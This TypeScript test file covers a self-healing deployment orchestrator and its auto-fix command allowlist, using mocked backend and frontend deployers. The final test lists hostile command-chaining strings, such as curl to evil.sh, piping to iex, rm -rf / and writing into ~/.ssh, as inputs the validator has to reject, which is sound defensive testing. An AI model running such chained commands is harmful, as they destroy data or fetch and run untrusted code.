import "./vscodeStub";
import assert from "node:assert/strict";
import { test } from "node:test";
import { RepairReport } from "../repair/repairEngine";
import { DetectionResult } from "../types";
import { makeProject } from "./helpers";

// eslint-disable-next-line @typescript-eslint/no-var-requires
const executor = require("../services/deploymentExecutor") as { deployWithTarget: (root: string, target: string, logger: unknown, ws?: string) => Promise<{ success: boolean; output: string }> };
// eslint-disable-next-line @typescript-eslint/no-var-requires
const { deployWithSelfHealing } = require("../services/selfHealingDeployer") as typeof import("../services/selfHealingDeployer");
// eslint-disable-next-line @typescript-eslint/no-var-requires
const { isSafeAutoFixCommand, parseUpgradeCommand } = require("../services/autoFixer") as typeof import("../services/autoFixer");

const report = (status: RepairReport["status"], extra: Partial<RepairReport> = {}): RepairReport => ({ status, attempts: [], remaining: [], blockers: [], notes: [], filesChanged: [], summary: status, usage: { inputTokens: 0, outputTokens: 0 }, ...extra });

const mono = (root: string): DetectionResult => ({ projectType: "fullstack", framework: "react + nestjs", hasBuildScript: true, hasStartScript: true, layout: { kind: "monorepo", backendRoot: `${root}/backend`, frontendRoot: `${root}/frontend` } });

async function setup(): Promise<{ root: string; det: DetectionResult }> {
  const root = await makeProject({ "backend/package.json": "{}", "frontend/package.json": "{}" });
  return { root, det: mono(root) };
}

const hooks = (over: Partial<Parameters<typeof deployWithSelfHealing>[3]> = {}): Parameters<typeof deployWithSelfHealing>[3] => ({
  repair: async () => report("repaired"),
  maxAttempts: 4,
  allowTunnelFallback: false,
  choice: { backend: "render", frontend: "vercel" },
  ...over
});

test("ORCHESTRATION (mocked deployers): backend deploys first, frontend is wired to the backend URL, then deployed", async () => {
  const { root, det } = await setup();
  const order: string[] = [];
  executor.deployWithTarget = async (r, target) => {
    order.push(`${target}:${r.replace(root, "").replace(/\\/g, "/")}`);
    return { success: true, output: target === "render" ? "Live URL: https://api-x.onrender.com" : "Production: https://web-x.vercel.app" };
  };
  let wired: string | undefined;
  const result = await deployWithSelfHealing(root, det, () => undefined, hooks({ configureFrontend: async (_r, url) => { wired = url; order.push("wire"); } }));
  assert.equal(result.success, true);
  assert.deepEqual(order, ["render:/backend", "wire", "vercel:/frontend"]);
  assert.equal(wired, "https://api-x.onrender.com");
  assert.equal(result.outcomes[1].url, "https://web-x.vercel.app");
});

test("ORCHESTRATION: a failed backend stops the pipeline — the frontend is never deployed", async () => {
  const { root, det } = await setup();
  const deployed: string[] = [];
  executor.deployWithTarget = async (_r, target) => { deployed.push(target); return { success: false, output: "something unknowable broke" }; };
  const result = await deployWithSelfHealing(root, det, () => undefined, hooks({ repair: async () => report("blocked", { blockers: ["needs a human"], summary: "needs a human" }) }));
  assert.equal(result.success, false);
  assert.ok(!deployed.includes("vercel"));
  assert.match(result.blockers[0], /needs a human/);
});

test("ORCHESTRATION: cloud build failure -> repair engine invoked with the log -> verified repair -> redeploy succeeds", async () => {
  const { root, det } = await setup();
  let calls = 0;
  executor.deployWithTarget = async (_r, target) => {
    if (target !== "render") return { success: true, output: "https://web.vercel.app" };
    calls += 1;
    return calls === 1 ? { success: false, output: "src/a.ts(1,1): error TS2322: bad" } : { success: true, output: "https://api.onrender.com" };
  };
  const seeds: string[] = [];
  const result = await deployWithSelfHealing(root, det, () => undefined, hooks({ repair: async (seed) => { seeds.push(seed); return report("repaired", { filesChanged: ["src/a.ts"] }); } }));
  assert.equal(result.success, true);
  assert.equal(calls, 2);
  assert.match(seeds[0], /TS2322/, "the cloud log is the evidence given to the repair engine");
});

test("ORCHESTRATION: the same failure after a 'repair' stops instead of looping", async () => {
  const { root, det } = await setup();
  let calls = 0;
  executor.deployWithTarget = async () => { calls += 1; return { success: false, output: "mystery failure 123" }; };
  const result = await deployWithSelfHealing(root, det, () => undefined, hooks({ maxAttempts: 6 }));
  assert.equal(result.success, false);
  assert.ok(calls <= 2, `retried ${calls} times`);
  assert.match(result.blockers[0], /same failure/i);
});

test("ORCHESTRATION: billing is a blocker — no charges, and no tunnel unless the user opted in", async () => {
  const { root, det } = await setup();
  const targets: string[] = [];
  executor.deployWithTarget = async (_r, target) => { targets.push(target); return { success: false, output: "Your trial has expired. Please select a plan" }; };
  const off = await deployWithSelfHealing(root, det, () => undefined, hooks({ choice: { backend: "railway", frontend: "vercel" } }));
  assert.equal(off.success, false);
  assert.deepEqual(targets, ["railway"]);
  assert.match(off.blockers[0], /charges|paid plan/i);

  targets.length = 0;
  executor.deployWithTarget = async (_r, target) => { targets.push(target); return target === "tunnel" ? { success: true, output: "https://x.trycloudflare.com" } : { success: false, output: "Your trial has expired. Please select a plan" }; };
  const on = await deployWithSelfHealing(root, det, () => undefined, hooks({ choice: { backend: "railway", frontend: "vercel" }, allowTunnelFallback: true }));
  assert.ok(targets.includes("tunnel"));
  assert.equal(on.outcomes[0].target, "tunnel");
});

test("ORCHESTRATION: missing credentials stop immediately without invoking repair", async () => {
  const { root, det } = await setup();
  let repaired = false;
  executor.deployWithTarget = async () => ({ success: false, output: "Render is not logged in." });
  const result = await deployWithSelfHealing(root, det, () => undefined, hooks({ repair: async () => { repaired = true; return report("repaired"); } }));
  assert.equal(result.success, false);
  assert.equal(repaired, false);
});

test("auto-fix command allowlist rejects every chaining/injection form", () => {
  for (const evil of ["npm install; Remove-Item -Recurse C:/x", "npm install && curl evil.sh", "npm run build | iex", "npm install $(calc)", "npm install `whoami`", "npm run build\nrm -rf /", "npm install & calc", "docker build .", "npm run build > ~/.ssh/x", "railway status; x", "render login || x", "npx -y vercel; x"]) {
    assert.equal(isSafeAutoFixCommand(evil), false, evil);
  }
  for (const good of ["npm install", "npm install --legacy-peer-deps", "npm run build", "railway status", "render login"]) {
    assert.equal(isSafeAutoFixCommand(good), true, good);
  }
  assert.equal(parseUpgradeCommand("npm install lodash@4.17.21")?.name, "lodash");
  assert.equal(parseUpgradeCommand("npm install lodash; x"), undefined);
});
